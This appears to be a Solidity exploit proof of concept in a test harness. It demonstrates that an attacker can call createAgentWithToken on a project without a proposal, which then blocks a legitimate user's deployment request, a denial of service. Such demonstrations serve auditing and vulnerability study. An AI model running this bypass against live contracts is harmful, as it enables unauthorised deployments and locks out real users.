// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L10b1_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        address legitUser = vm.addr(0xB0B);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Probe 1: legit user creates deployment on fresh project A (must succeed)
        bytes32 projectA = keccak256("project-A-l02");
        bytes memory legitDataA = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            projectA, "proposalA", "http://example.com"
        );
        vm.prank(legitUser);
        (bool okBefore,) = _probe("deploymentRequest", address(blueprint), legitDataA);
        assertTrue(okBefore, "legit deployment before should succeed");

        // Attack: attacker creates deployment on fresh project B without proposal
        bytes32 projectB = keccak256("project-B-l02");
        bytes memory attackData = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectB, "dummy", attacker, "http://example.com", address(mockToken)
        );
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), attackData);
        assertTrue(ok, "bypass failed: deployment without proposal should succeed");

        // Probe 2: legit user tries to create deployment on project B — should fail
        bytes memory legitDataB = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            projectB, "proposalB", "http://example.com"
        );
        vm.prank(legitUser);
        (bool okAfter,) = _probe("deploymentRequest", address(blueprint), legitDataB);
        assertFalse(okAfter, "legit deployment after should fail (DoS)");

        _impact("broken_invariant", 1);
    }
}
